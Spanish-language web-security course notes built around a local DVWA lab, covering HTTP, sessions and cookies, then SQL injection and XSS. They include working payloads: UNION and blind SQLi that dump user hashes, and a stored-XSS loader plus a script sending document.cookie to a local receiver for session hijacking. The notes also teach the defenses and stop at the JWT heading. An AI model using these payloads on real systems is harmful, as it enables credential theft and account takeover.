# C2 · Web — Conceptos (30 min)

<!-- !!! abstract "Embudo"
    De la **idea madre** (arriba) a las **tres familias** concretas (abajo). Cada nivel acota más;
    al final, cada familia tiene su [mini-lab](mini-labs.md) de práctica. -->

<!-- | Nivel | Min | Qué |
|---|---|---|
| 1–3 | 0–15 | lo general: confianza, HTTP, el patrón común |
| 4–6 | 15–28 | lo específico: SQLi, XSS, APIs (JWT/IDOR) |
| 7 | 28–30 | puente a los CTFs | -->

## 1 · Modelo de confianza web

- Cliente ↔ servidor: el navegador manda **peticiones**, el servidor **responde**.
- Regla de oro: **todo lo que llega del cliente es input no confiable** — URL, formularios, headers,
  cookies. El usuario puede cambiarlo **todo**.
- Una vulnerabilidad web = **el servidor confía en algo que no debería**. De aquí cuelgan las tres
  familias de hoy.

<div style="height: 360px"></div>

## 2 · El canal: HTTP

Aquí "HTTP" significa el **protocolo de aplicación**: métodos, headers, estado,
sesión y los sitios por donde entra tu input. Ese protocolo es el mismo lo uses
sobre texto plano o sobre TLS. HTTPS no es un protocolo aparte: es el mismo HTTP
dentro de un túnel cifrado. Por eso solo la subsección 2.4 distingue HTTP de
HTTPS, que es la única sobre el transporte. Regla: si hablas de semántica, di
HTTP (vale para ambos); si hablas de cifrado, HTTP vs HTTPS.

### 2.1 · HTTP: el canal

- El navegador manda una **petición**, el servidor devuelve una **respuesta**. Una por una.
- HTTP es **sin estado** (stateless): cada petición llega sola, el servidor no recuerda la anterior.

Acciones típicas detrás de ese intercambio, según el método:

| Acción | Método | Dónde va el dato |
|---|---|---|
| Ver una página | GET | — |
| Buscar | GET | query string |
| Login o enviar un formulario | POST | cuerpo |
| Crear o actualizar vía API | PUT / PATCH | cuerpo |
| Borrar vía API | DELETE | ruta o cuerpo |

??? example "Stateless, en concreto"
    Pides `/carrito` dos veces. HTTP, por sí solo, trata la segunda como si nunca
    hubiera visto la primera: no sabe que ya añadiste un producto. Sin algo que te
    identifique en cada petición, el carrito se pierde. Igual con el login: te
    logueas, recargas, y sin la cookie el servidor te pide login otra vez. Por eso
    hace falta la cookie o el token de 2.3.

<div style="height: 360px"></div>

### 2.2 · Anatomía y métodos

Una petición tiene **método**, ruta, **headers**, **cookies** y **cuerpo**. La
respuesta tiene código de estado, headers y cuerpo.

Métodos que verás:

- **GET** — pide un recurso; los datos van en la URL (query string).
- **POST** — envía datos; van en el cuerpo.
- **PUT / DELETE / PATCH** — crean, borran o modifican; habituales en APIs REST.
  Importan para IDOR: cambias el método y el id para tocar un recurso ajeno.

Tu input entra por cuatro sitios: **query string**, **cuerpo**, **headers** y
**cookies**. Esos son los puntos de inyección del resto de la clase.

<div style="height: 360px"></div>

??? note "Anatomía de una petición"
    ```http
    POST /login HTTP/1.1
    Host: tienda.htb
    Cookie: session=eyJ...              ← quién eres
    Content-Type: application/x-www-form-urlencoded

    username=jenny&password=1234        ← tu input (no confiable)
    ```
    Todo lo editable por ti —ruta, cookie, cuerpo— es un punto de entrada potencial.

??? note "¿Y las versiones? HTTP/1.1, /2, /3"
    Coexisten las tres. Cambian el transporte y el rendimiento: texto frente a
    binario, multiplexado, y /3 sobre QUIC/UDP. No cambian la semántica. Los
    métodos, los headers y el cuerpo son iguales, así que la superficie de ataque
    es la misma. Por eso razonamos sobre "HTTP" a secas.

??? note "¿Qué es un User-Agent?"
    Un header que el navegador manda para decir qué es: navegador y sistema. Es
    solo texto y editable. `curl` manda `curl/7.81.0`; lo cambias con
    `-H "User-Agent: lo-que-sea"`. Que sea editable es la razón de que un header
    también cuente como input no confiable.

??? example "Práctica: ver dónde cae tu input (httpbin)"
    httpbin devuelve dónde aterrizó cada dato, así ves los cuatro sitios.
    Levántalo local para no exponer tu IP y trabajar offline:

    ```bash
    docker run -d --name httpbin -p 8088:80 kennethreitz/httpbin
    ```

    ```bash
    curl "http://localhost:8088/get?q=hola"                          # query  -> "args"
    curl -X POST http://localhost:8088/post -d "user=admin&pw=1234"  # cuerpo -> "form"
    curl http://localhost:8088/headers -H "User-Agent: PRUEBA"       # header -> "headers"
    curl http://localhost:8088/cookies -b "session=abc"              # cookie -> "cookies"
    curl -X PUT http://localhost:8088/anything -d "x=1"              # método -> "method"
    ```

    En el navegador: DevTools (F12) → Network → clic en una petición →
    "Copy as cURL" para repetirla en terminal. En Firefox, "Edit and Resend" para
    tocarla y reenviarla.

    Puertos de este material: httpbin en 8088, DVWA en 8081, Burp en 8080. Se eligen
    distintos a propósito para que corran a la vez sin chocar.

??? note "Manejar el contenedor: arrancar, parar, borrar"
    `docker run` crea y arranca a la vez, y falla si ya existe uno con ese nombre.
    Si el contenedor ya está creado, no uses `run` otra vez: usa start/stop.

    ```bash
    docker ps                # los que corren (añade -a para incluir parados)
    docker stop httpbin      # pausar (conserva el contenedor y su puerto)
    docker start httpbin     # arrancar de nuevo el mismo
    docker rm httpbin        # borrar (debe estar parado)
    docker rm -f httpbin     # borrar aunque esté corriendo
    ```

    Crear de cero, solo si no existe ya uno con ese nombre:

    ```bash
    docker run -d --name httpbin -p 8088:80 kennethreitz/httpbin
    ```

    Resumen: `run` = crear y arrancar; `start` / `stop` = resucitar o pausar el
    mismo; `rm` = borrar. Cambia `httpbin` por `dvwa` para el otro contenedor.

??? note "Si un puerto ya está ocupado (address already in use)"
    El error `address already in use` significa que otro proceso tiene ese puerto.
    Burp, por ejemplo, ocupa el 8080 con su proxy. Dos pasos:

    Ver quién lo usa (cambia el número por el tuyo):

    ```bash
    ss -ltnp | grep :8088
    ```

    Si devuelve una línea, ese puerto está tomado: elige otro libre en el
    `-p PUERTO:80` (8088, 8090, 9090…).

    Recrear el contenedor en el puerto nuevo. Sirve esté creado, parado o corriendo:

    ```bash
    docker rm -f httpbin 2>/dev/null; docker run -d --name httpbin -p 8088:80 kennethreitz/httpbin
    ```

    `docker start` no sirve aquí: el mapeo de puerto queda fijo al crear el
    contenedor. Si el puerto original choca, hay que borrarlo y volver a crearlo con
    el `-p` nuevo. `rm -f` elimina cualquier contenedor previo con ese nombre en el
    estado que sea; `2>/dev/null` ignora el error si no existía.

??? example "Práctica: capturar y seguir una sesión con Wireshark"
    Necesitas una app con formulario de login y cookie de sesión. httpbin no sirve
    aquí (no tiene login ni sesión). DVWA sí, y va sobre HTTP plano:

    ```bash
    docker run -d --name dvwa -p 8081:80 vulnerables/web-dvwa
    ```

    1. Abre `http://localhost:8081`. La primera vez te manda a `setup.php`: pulsa
       "Create / Reset Database". Luego entra con `admin` / `password`.
    2. En Wireshark, captura en Loopback (`lo`): el tráfico a `localhost:8081` pasa
       por loopback. Filtro de captura opcional: `tcp port 8081`.
    3. Filtro de visualización base: `http` (solo HTTP). Solo peticiones: `http.request`.
    4. El envío del formulario es `POST /login.php`; su cuerpo lleva `username`,
       `password` y `user_token`, en claro.
    5. Seguir un mensaje: clic derecho en una petición → Follow → HTTP Stream. Ves
       request y response juntos.
    6. Seguir la sesión entera por la cookie: `http.cookie contains "PHPSESSID=<valor>"`.
       Devuelve todas las peticiones de ese usuario. Por conexión concreta,
       `tcp.stream eq N`.

    Captura HTTP plano. Sobre HTTPS solo verás TLS cifrado, salvo que tengas la
    clave. Ese contraste es lo de 2.4: el sniffer lo ve todo en claro, el cifrado
    lo ciega.

??? example "Burp en 5 pasos"
    Burp es un proxy que se mete entre el navegador y el servidor. Su navegador
    embebido ya trae el proxy y el certificado puestos, así que intercepta HTTP y
    HTTPS sin configurar nada. Cinco funciones, en orden de uso:

    1. **Intercept** (Proxy → Intercept). Con "Intercept is on", Burp congela la
       petición antes de que llegue al servidor. Editas un campo (el User-Agent, el
       cuerpo) y pulsas "Forward" para dejarla salir. Muestra que el mensaje pasa
       por ti y lo puedes tocar: el cliente no es de fiar.
    2. **HTTP history** (Proxy → HTTP history). Con Intercept apagado, queda el
       registro de todo. Clic en una petición → pestaña "Request" → ves el mensaje
       crudo con sus cuatro partes: línea de solicitud, headers, cookie y cuerpo.
    3. **Repeater**. Clic derecho → "Send to Repeater". Editas un campo y pulsas
       "Send" las veces que quieras, con la respuesta al lado. Es la prueba manual:
       mandas una comilla en el login y miras si el servidor responde distinto. Aquí
       se prueban SQLi y XSS (datos leídos como código).
    4. **Inspector / Decoder**. Pegas un valor y lo decodificas: URL, Base64, o un
       JWT que se abre en sus tres partes. Sirve para leer qué dice una cookie o un
       token sobre tu identidad (familia APIs, sección 6).
    5. **Intruder**. Clic derecho → "Send to Intruder". Marcas un punto (por
       ejemplo `id=123`) y Burp lo repite con una lista de valores. Automatiza la
       manipulación: fuzzing y fuerza bruta. En Community va limitado a propósito;
       sirve para la idea, no para atacar a volumen.

    Wireshark y Burp se complementan: Wireshark observa el tráfico sin tocarlo;
    Burp se mete en medio y lo modifica. Sobre HTTPS, Burp lee las cabeceras porque
    es un extremo con su propia CA; en el cable ese tráfico va cifrado (2.4).

### 2.3 · Estado y sesión

- HTTP no recuerda. Para saber quién eres en cada petición, el servidor te da una
  **cookie** o un **token** tras el login. Lo reenvías en cada petición.
- Es el puente a la familia **APIs**: si el token se puede falsificar (JWT) o el
  id se puede cambiar (IDOR), te vuelves otro.

Cómo se establece la sesión, paso a paso:

1. Primer contacto: el servidor te da una cookie de sesión con `Set-Cookie`.
   Es un id anónimo, aún sin identidad. El navegador la guarda.
2. Mandas `POST /login` con usuario y clave. La petición ya lleva esa cookie.
3. El servidor valida y, del lado servidor, ata ese id a tu cuenta.
4. En cada petición siguiente el navegador reenvía `Cookie: session=...`.
5. El servidor reconoce el id y sabe quién eres.
6. La sesión termina con logout o cuando la cookie expira.

<div style="height: 360px"></div>

??? note "¿Qué es una cookie?"
    Un dato pequeño que el servidor te deja con `Set-Cookie`. El navegador lo
    reenvía en cada petición al mismo sitio, sin que hagas nada. Es el mecanismo
    que carga tu identidad de sesión. Como lo reenvías tú, también es editable: de
    ahí los ataques de la familia APIs.

??? note "El login no siempre trae Set-Cookie"
    En DVWA el id se emite en el primer GET, no en el login. El `POST /login`
    ya viajó con la cookie puesta. Un sitio bien hecho sí manda un `Set-Cookie`
    nuevo al loguear: rota el id para que un id capturado antes del login no
    sirva después. Esa defensa se llama protección contra session fixation.

??? note "La cookie viaja en cada petición, también en los GET"
    No es exclusiva de los POST. Tras el login, un `GET /index.php` normal ya
    lleva `Cookie: session=...`. El navegador la adjunta a toda petición al
    dominio, sin importar el método. Basta con tener la sesión activa para que
    el servidor te reconozca en cualquier clic.

??? note "Flags de seguridad de una cookie"
    `Set-Cookie` admite marcas que limitan el uso de la cookie:

    - `HttpOnly`: JavaScript no puede leerla. Corta el robo de sesión por XSS.
    - `Secure`: solo se envía por HTTPS. Evita que viaje en claro.
    - `SameSite`: controla si se adjunta en peticiones desde otro sitio.
      Defensa contra CSRF.
    - `Partitioned`: aísla la cookie por sitio incrustado. Corta el rastreo
      entre sitios (CHIPS).

    Una cookie de sesión sin `HttpOnly` ni `Secure` es un objetivo fácil.

??? note "`user_token` y CSRF"
    En el body del `POST /login` de DVWA aparece un campo `user_token`. Es un
    token anti-CSRF: un valor que el servidor pone en el formulario y espera de
    vuelta al enviarlo. Cambia en cada carga de la página.

    Protege las peticiones que cambian estado. Un sitio atacante puede hacer que
    tu navegador mande un `POST` con tu cookie, pero no puede leer ni adivinar
    ese token, así que el servidor rechaza la petición forjada. Es el contrapeso,
    en el body, de lo que `SameSite` hace en la cabecera.

    El nombre es cosa de cada framework: `csrfmiddlewaretoken` en Django,
    `authenticity_token` en Rails, `_token` en Laravel,
    `__RequestVerificationToken` en ASP.NET. El concepto es el mismo.

Estado y sesión son de la capa de aplicación. HTTPS no añade estado, solo cifra.
La misma cookie viaja igual, solo que protegida en tránsito (flag `Secure`, ver
2.4). Por eso aquí decimos "HTTP" sin más: vale para HTTP y HTTPS.

??? note "Sesión HTTP ≠ sesión TLS"
    Existe algo llamado "sesión TLS" (session tickets o resumption): es reusar el
    handshake de cifrado para no renegociarlo cada vez. No tiene nada que ver con
    tu identidad de login. Mismo nombre, capa distinta.

### 2.4 · HTTP vs HTTPS

- `HTTPS = HTTP + TLS`. TLS es una capa entre HTTP y TCP: **cifra y autentica el
  transporte**, no la aplicación.
- TLS protege contra un tercero que escucha el cable (sniffing, MITM). No protege
  contra el **endpoint**: el atacante es un extremo de la conexión y tiene la
  clave en su navegador.
- Las tres familias funcionan igual con o sin TLS. El ataque vive en la capa de
  aplicación, encima del túnel.
- Puente a C1: HTTPS mata al sniffer pasivo que roba una contraseña del cable. No
  mata a SQLi, a XSS ni a los ataques de identidad.

<div style="height: 360px"></div>

??? note "¿Qué protege TLS y qué no?"
    - Transporte: sí. Un tercero no lee ni altera el tráfico.
    - Aplicación: no. El servidor recibe el request en claro tras descifrar; la
      vulnerabilidad sigue ahí.
    - Endpoint: no. Tú controlas tu navegador y lees tu propia cookie descifrada.
    - Relacionado con TLS pero fuera del alcance de las tres familias: el flag
      `Secure` de las cookies, HSTS, el mixed content y la validación del certificado.

### 2.5 · Herramientas

Para ver y tocar el canal:

- **DevTools (F12)** → pestañas Network y Storage.
- **`curl`** → repetir y modificar una petición desde la terminal.
- **Burp Suite** → proxy que intercepta y edita el tráfico.

Burp intercepta HTTPS instalando su propia **CA** en tu máquina: hace de
intermediario autorizado, así que ves el texto plano aunque el sitio use HTTPS.

## 3 · El patrón común

Una sola idea, tres caras. Un dato del usuario **cruza una frontera** y el otro lado lo **interpreta**
como algo con poder:

- como **consulta a la base de datos** → **SQLi**
- como **HTML / JavaScript en el navegador** → **XSS**
- como **identidad o permiso** → **APIs: JWT / IDOR**

Debajo hay dos subpatrones. Distinguirlos explica por qué JWT e IDOR van juntos:

- Datos leídos como **código** → SQLi y XSS. Es **inyección**.
- Datos leídos como **identidad** → JWT e IDOR. Es **control de acceso**. Por eso
  se agrupan en APIs.

<div style="height: 360px"></div>

Cómo se detecta: manda algo que, si cruza como código o identidad, se delate.

| Si sospechas… | Mandas… | Se delata si… |
|---|---|---|
| SQL | una comilla `'` | la página rompe o cambia |
| HTML/JS | un marcador (`<b>`, texto único) | aparece sin escapar |
| identidad | toqueteas el token o el id | te deja ver o ser a otro |

Las tres familias son el mismo error: mezclar datos con código o con identidad.

## 4 · SQLi

El input entra en una **consulta SQL** sin separar datos de código. Es el subpatrón
de **código** de la sección 3: tu dato se lee como SQL.

Primero detectas, luego explotas:

- **Señal:** una comilla `'` rompe la página o cambia el comportamiento.
- **Bypass de login:** `' OR 1=1 -- ` vuelve el `WHERE` siempre-verdadero.
- **UNION:** pegar un `UNION SELECT` para leer **otras tablas** (usuarios, hashes).
- **Blind:** sin ver el resultado directo; se infiere por **booleano** o por **tiempo**.

Causa raíz: la app **concatena** tu input en la consulta. El arreglo son las
**consultas parametrizadas** (prepared statements): mandan datos y código por
canales separados, así el input nunca se interpreta como SQL.

??? example "SQLi en DVWA paso a paso"
    Lab local, nivel de seguridad **Low**. Módulo "SQL Injection". El punto de
    inyección es el `id` de la query string:

    ```
    GET /vulnerabilities/sqli/?id=1&Submit=Submit
    ```

    La consulta del servidor concatena ese `id`:

    ```sql
    SELECT first_name, last_name FROM users WHERE user_id = '$id';
    ```

    **1 · Señal.** Manda una comilla sola en el campo: `'`. La página devuelve un
    error de sintaxis de MariaDB. Eso confirma dos cosas: tu entrada llega cruda a
    la consulta y el gestor es MariaDB. Es SQLi basada en errores.

    **2 · Cuadrar las comillas.** El template ya pone la comilla de cierre. Si
    mandas `1' OR '1'='1'` con comilla al final, quedan impares y rompe
    (`...'1'='1''`). Dos salidas:

    ```
    1' OR '1'='1          (sin comilla final; el template la cierra)
    1' OR '1'='1' -- -    (el -- - comenta el resto del template)
    ```

    El `-- -` (guion guion espacio guion) comenta lo que queda de la consulta
    original. Te libra de contar comillas. Úsalo siempre.

    **3 · Contar columnas.** Un `UNION` exige el mismo número de columnas en ambos
    lados. Para saber cuántas devuelve la consulta, sube el `ORDER BY` hasta que
    falle:

    ```
    1' ORDER BY 2 -- -    funciona
    1' ORDER BY 3 -- -    Unknown column '3' in 'order clause'  → son 2 columnas
    ```

    **4 · Enumerar tablas y columnas.** No adivines los nombres. Toda base
    MySQL/MariaDB expone sus metadatos en `information_schema`:

    ```
    1' UNION SELECT table_name, NULL FROM information_schema.tables -- -
    1' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users' -- -
    ```

    La primera lista las tablas (ves `users`); la segunda, sus columnas (ves
    `user`, `password`).

    **5 · Extraer.** Con 2 columnas confirmadas y los nombres conocidos:

    ```
    1' UNION SELECT user, password FROM users -- -
    ```

    Devuelve usuarios y hashes. El mapeo de salida sigue el orden del `SELECT`
    original: `First name` ← columna 1 (`user`), `Surname` ← columna 2
    (`password`). Por eso los hashes aparecen bajo "Surname".

    Los hashes son MD5 sin sal (`5f4dcc3b5aa765d61d8327deb882cf99` es MD5 de
    `password`). Crackeables al instante, pero eso ya es la familia de
    credenciales, no SQLi.

    Nivel **Medium**: el `id` pasa a viajar por POST y con algo de filtrado. Mismo
    ataque, el punto de inyección se mueve al body. Buen contraste GET vs POST.

<div style="height: 360px"></div>

??? question "¿Por qué una comilla delata la inyección?"
    La app construye algo como `SELECT * FROM users WHERE user = '<tu_input>'`. Tu
    `'` cierra la cadena antes de tiempo; lo que sigue queda como SQL suelto y mal
    formado → error o cambio de comportamiento. Si una comilla altera la
    respuesta, tu dato se está leyendo como código, no como texto. Esa es la
    confirmación.

*Figura a dibujar: dónde cae el id por nivel. Low entre comillas, Medium numérico con hex, High en ventana aparte.*

<div style="height: 360px"></div>

??? example "Las defensas que fallan: Medium y High"
    DVWA no sube el filtrado nivel a nivel. Cada nivel muestra una defensa
    distinta, y casi todas son incompletas.

    **Medium.** El formulario pasa a un desplegable (1-5) y el `id` viaja por
    POST. El servidor escapa las comillas con `mysqli_real_escape_string`, pero
    inserta el `id` en la consulta **sin comillas**:

    ```sql
    SELECT first_name, last_name FROM users WHERE user_id = $id;
    ```

    El desplegable es validación de cliente: se salta forjando la petición con
    Burp. Y como el `id` va sin comillas, inyectas en contexto numérico sin
    necesitar `'`:

    ```
    id=1 OR 1=1
    id=0 UNION SELECT user, password FROM users
    ```

    Donde normalmente usarías una comilla (filtrar por un nombre) usas
    hexadecimal, que no lleva comillas y el escape no toca. `'dvwa'` se escribe
    `0x64767761`:

    ```
    id=0 UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema=0x64767761
    ```

    **High.** El `id` se teclea en una ventana aparte y se guarda en la sesión; el
    resultado aparece en otra página. No es un filtro de entrada, es una molestia
    para los escáneres automáticos: el input y la salida van en peticiones
    distintas. La consulta vuelve a usar comillas y no escapa, así que inyectas
    como en Low. Un `LIMIT 1` al final intenta limitar la salida, y el `-- -` lo
    comenta:

    ```
    0' UNION SELECT user, password FROM users -- -
    ```

*Figura a observar: el oráculo sí/no y la búsqueda binaria.*

![SQLi a ciegas: oráculo y búsqueda binaria](assets/sqli-a-ciegas-binaria.svg)

<div style="height: 360px"></div>

??? example "SQLi a ciegas en DVWA"
    Módulo "SQL Injection (Blind)", nivel Low. La página no muestra datos ni
    errores, solo "User ID exists" o "User ID is MISSING". Es un oráculo de sí/no.

    **Oráculo.** Una condición verdadera da "exists"; una falsa, "missing":

    ```
    1' AND 1=1 -- -    User ID exists      (sí)
    1' AND 1=2 -- -    User ID is MISSING  (no)
    ```

    Si las dos respuestas difieren, puedes preguntar por los datos. "exists" es la
    respuesta afirmativa, no el dato impreso.

    **Extraer.** Preguntas por el dato con condiciones. Para no tantear letra a
    letra, comparas y haces búsqueda binaria, unas 7 preguntas por carácter:

    ```
    1' AND LENGTH(database())=4 -- -              ¿mide 4?  (exists: sí)
    1' AND SUBSTRING(database(),1,1)>'m' -- -     ¿la 1ª letra pasa de la m?
    1' AND SUBSTRING(database(),1,1)='d' -- -     ¿es 'd'?  (exists: sí)
    ```

    **Por tiempo.** Si el mensaje no cambia, el retardo es la señal:

    ```
    1' AND IF(SUBSTRING(database(),1,1)='d', SLEEP(3), 0) -- -
    ```

    Si la respuesta tarda 3 segundos, la condición era verdadera.

    A mano, un hash son cientos de peticiones. En la práctica lo automatiza
    **sqlmap**, que lanza estas mismas preguntas miles por minuto.

*Figura a observar: estructura y datos por canales separados.*

![Consultas parametrizadas: canales separados](assets/sqli-consultas-parametrizadas.svg)

<div style="height: 360px"></div>

??? example "La defensa: consultas parametrizadas"
    Nivel Impossible. El arreglo no es filtrar mejor, es dejar de concatenar. La
    consulta se prepara con un hueco y el valor se enlaza aparte:

    ```php
    $data = $db->prepare('SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;');
    $data->bindParam(':id', $id, PDO::PARAM_INT);
    ```

    El motor recibe primero la consulta con el hueco (`:id`) y fija su estructura.
    El valor llega después, por un canal separado, como dato puro. Por más
    comillas o `UNION` que lleve, ya no cambia la consulta: llega tarde.

    El mismo payload, dos tratos:

    ```sql
    -- Concatenado (Low/High): el payload se vuelve SQL y vuelca la tabla
    SELECT first_name, last_name FROM users
      WHERE user_id = '0' UNION SELECT user,password FROM users -- -'
    ```

    ```sql
    -- Parametrizado: el payload entra como valor, no como SQL
    SELECT first_name, last_name FROM users WHERE user_id = ?
    -- con  ? = 0' UNION SELECT user,password FROM users -- -
    ```

    El concatenado devuelve los cinco usuarios; el parametrizado, ninguno.
    Impossible además valida con `is_numeric($id)`. La regla: no sanees la
    concatenación, elimínala.

*Figura a dibujar: el mismo patrón alrededor. Un dato cruza una frontera y se lee como código.*

<div style="height: 360px"></div>

Más allá del lab, la inyección tiene variantes que no aparecen aquí: **second-order**
(el payload se guarda y se dispara en otra consulta más tarde), **out-of-band** (los
datos salen por un canal aparte, como DNS, cuando no hay respuesta útil), **stacked
queries** (encadenar varias sentencias) y hasta ejecución de comandos en el servidor.
La causa y el arreglo no cambian: datos mezclados con código, y consultas
parametrizadas.

## 5 · XSS

El input se **refleja en el HTML/JS** y se ejecuta en el navegador de **otra
víctima**. Es el subpatrón de **código** de la sección 3, como SQLi, pero aquí el
código cruza de vuelta al navegador, no a la BD.

Primero detectas, luego explotas:

- **Señal:** un marcador (`<b>abc</b>`, texto único) aparece tal cual, sin escapar.
- **Tipos, según quién escribe tu input:**
    - **reflejado:** el servidor lo devuelve en la respuesta inmediata.
    - **almacenado:** el servidor lo guarda y lo sirve a otros.
    - **DOM:** el JavaScript del cliente lo escribe en la página.
- **Impacto típico:** robar la cookie de sesión → suplantar al usuario. Funciona
  igual en HTTPS: el script lee la cookie ya descifrada en el navegador (2.4).

Causa raíz: meter input en el HTML/JS **sin escapar**. El arreglo es **escapar
según el contexto** de salida (output encoding), con **CSP** como defensa en
profundidad.

<div style="height: 360px"></div>

??? question "¿Por qué un marcador delata el XSS?"
    Manda algo inocente que, si se interpreta como HTML, se note: `<b>abc</b>` o un
    texto único. Mira el código fuente de la respuesta. Si tu marcador aparece
    dentro de una etiqueta sin escapar (o se ve en negrita), tu input se está
    leyendo como HTML, no como texto. Esa es la confirmación, antes de tirar
    `<script>`.

??? example "XSS en DVWA paso a paso"
    Lab local, nivel **Low**. Hay tres módulos, uno por tipo. El mismo input,
    distinto quién lo escribe y a quién le llega.

    **Reflejado** (módulo "XSS (reflected)"). El campo "What's your name?" entra
    en la query string y vuelve en la misma respuesta:

    ```
    GET /vulnerabilities/xss_r/?name=<tu_input>
    ```

    1. Señal: escribe `<b>abc</b>`. Si sale en negrita, tu input se renderiza como
       HTML, no como texto.
    2. Ejecuta: `<script>alert(1)</script>`. Salta el alert → corre tu JavaScript.
    3. El impacto real: `<script>alert(document.cookie)</script>`. El alert muestra
       el `PHPSESSID`. La cookie de DVWA no trae `HttpOnly` (lo viste en 2.3), así
       que el script la lee. De ahí a robarla y suplantar la sesión hay un paso.

    Reflejado significa que tu input vuelve solo en **tu** respuesta. Para atacar a
    otro hay que hacerle abrir una URL con el payload. Es efímero.

    **Almacenado** (módulo "XSS (stored)"). Un libro de visitas con "Name" y
    "Message". El servidor **guarda** el mensaje. Mete en el mensaje:

    ```
    <script>alert(document.cookie)</script>
    ```

    Se guarda en la base. A partir de ahí, el script corre en el navegador de
    **cada** visitante que abra la página, sin que tú mandes nada. La víctima no
    eres tú y el disparo es más tarde. Ese es el salto de reflejado a almacenado:
    de efímero y dirigido a persistente y masivo.

    **DOM** (módulo "XSS (dom)"). El selector de idioma mete `default` en la URL y
    el JavaScript del cliente lo escribe en la página, sin pasar por el servidor:

    ```
    ?default=<script>alert(1)</script>
    ```

    Variante importante: si el payload va tras `#`, ni siquiera llega al servidor.
    El fragmento es solo del cliente. El servidor nunca ve el ataque, así que un
    filtro del lado servidor no lo detiene. El bug vive en el JavaScript, no en el
    backend.

    Causa raíz y arreglo: la app mete tu input en el HTML sin escapar. El arreglo
    es escapar según el contexto de salida (`htmlspecialchars` en PHP), con **CSP**
    como defensa en profundidad. En nivel Medium DVWA filtra `<script>` con una
    lista negra, que se evade con otros vectores (`<img src=x onerror=...>`); es la
    lección de por qué filtrar por lista negra no basta.

![XSS almacenado: robar la sesión de otra víctima](assets/xss-almacenado-flujo.svg)

??? example "Robo de sesión de punta a punta (almacenado)"
    El `alert` solo prueba que corre JS. El impacto real es **robar la cookie de
    sesión** de la víctima y suplantarla. Tres piezas:

    - **DVWA** (`localhost:8081`): la app vulnerable; guarda y sirve el script.
    - **Navegador de la víctima**: ejecuta el script y lee su cookie.
    - **Receptor** (`localhost:9000`): el servidor del atacante que recibe la
      cookie. Es un `python3 -m http.server 9000` sobre `lab/xss-receptor/`.

    **1 · El atacante inyecta la trampa.** En el guestbook (XSS stored, Low) firma
    un mensaje con un cargador que trae su script desde el receptor:

    ```
    <script src=//localhost:9000/x.js></script>
    ```

    Se guarda en la base. En la lista sale como un mensaje **vacío**: una etiqueta
    `<script>` no pinta texto.

    ![La trampa guardada: el mensaje se ve vacío](assets/xss-stored-trampa.png)

    El `x.js` que sirve el receptor hace el robo:

    ```js
    new Image().src = "http://localhost:9000/c?" + encodeURIComponent(document.cookie);
    ```

    Asignar un `src` dispara una petición a esa URL (como al cargar una imagen),
    llevando la cookie en la query. Silencioso, sin alert.

    **2 · La víctima cae.** Otro usuario, en otro navegador y con su propia sesión,
    abre el guestbook. Su navegador descarga `x.js` y lo ejecuta en el contexto de
    DVWA. En la terminal del receptor caen dos líneas:

    ```
    GET /x.js
    GET /c?PHPSESSID%3D...%3B%20security%3Dlow
    ```

    `%3D`=`=`, `%3B`=`;`, `%20`=espacio. Ahí está el `PHPSESSID` de la víctima,
    fuera de DVWA.

    **3 · El atacante suplanta.** Con ese `PHPSESSID`, en Burp Repeater pide una
    página de DVWA cambiando la cookie por la robada. El servidor le sirve la
    sesión de la víctima, sin contraseña:

    ![Suplantación: el atacante navega como la víctima](assets/xss-stored-suplantacion.png)

    La página responde con "Username: gordonb": el atacante es otro usuario sin
    saber su clave. Funciona porque la sesión se identifica solo por el `PHPSESSID`,
    y porque la cookie no trae `HttpOnly` (si lo trajera, `document.cookie` no la
    leería).

??? note "El impacto: más que robar la cookie"
    Robar la sesión es el caso de demo, pero XSS es **ejecutar tu JavaScript como la
    víctima**. Desde ahí:

    - **Actuar en su nombre** con `fetch` (cambiar su correo, transferir, publicar).
      Funciona aunque la cookie sea `HttpOnly`: el navegador la adjunta solo.
    - **Leer `localStorage` / `IndexedDB`**: si el token (un JWT) vive ahí, se roba.
      `HttpOnly` no protege `localStorage`.
    - **Keylogging**, **phishing** con un login falso en la página real, robo del
      token anti-CSRF, defacement, redirección, o un gusano que se reinyecta solo.

    Por eso `HttpOnly` no es cura total: frena el robo de la cookie, no "actuar como
    la víctima". La cura real es que tu código no llegue a ejecutarse.

??? example "Las defensas que fallan: Medium y High"
    **Medium.** El servidor filtra `<script>` con una lista negra: lo borra del
    texto, así que el payload directo ya no corre. Pero una lista negra solo tapa lo
    que enumera, y se evade con un vector que ejecuta JS sin la palabra `script`:

    ```
    <img src=x onerror=alert(1)>
    ```

    La imagen `x` no existe, la carga falla, y el navegador ejecuta el `onerror`.
    La lección: filtrar por lista negra no basta, siempre queda un vector fuera.

    **High.** Filtro más estricto (quita variantes de `script` con una expresión
    regular), pero sigue siendo lista negra, y hay vectores que la sortean. El
    enfoque está mal de raíz: enumerar lo malo nunca es completo.

??? example "La defensa: prevenir XSS en capas"
    **1 · Escapar la salida, según el contexto.** El arreglo no es filtrar la
    entrada, es escapar el dato al imprimirlo, para que salga como texto. El escape
    depende de dónde cae:

    - cuerpo HTML → entidades. En PHP, `htmlspecialchars($comentario)`.
    - atributo → escape de atributo, y comillas siempre.
    - dentro de JavaScript → mejor no meter datos ahí; si hace falta, por `data-*` o JSON.
    - URL (`href`, `src`) → `urlencode`.

    El mismo dato escapado para HTML sigue siendo peligroso en un atributo o en JS:
    cada contexto tiene su escape.

    **2 · Usa un framework que auto-escapa.** React, Vue, Angular o plantillas como
    Twig/Jinja escapan por defecto. Solo hay XSS si desactivas el escape a mano
    (`dangerouslySetInnerHTML`, `v-html`, `|safe`).

    **3 · Si debes permitir HTML, sanea con lista blanca.** Con una librería vetada
    (**DOMPurify**) que deja `<b>` y quita `<script>` y los `on*`. Nunca una lista
    negra propia.

    **4 · Defensa en profundidad.**

    - **CSP** (`Content-Security-Policy`): `script-src 'self'` bloquea scripts inline
      y externos; aunque se cuele el payload, el navegador no lo corre.
    - Cookies **`HttpOnly`**, `Secure`, `SameSite`: con `HttpOnly`, el robo de cookie
      que montamos no funciona.

    Lo que **no** basta: listas negras de entrada (DVWA Medium/High). Enumerar lo
    malo nunca es completo.

## 6 · APIs: JWT e IDOR

El otro subpatrón de la sección 3: datos leídos como **identidad o permiso**. Dos
caras, según cómo atacan la identidad:

- **JWT** la **falsifica** (forjar o re-firmar el token).
- **IDOR** la **abusa** (usar tu identidad legítima para pedir un recurso ajeno).

### 6.1 · JWT: el token es tu identidad firmada

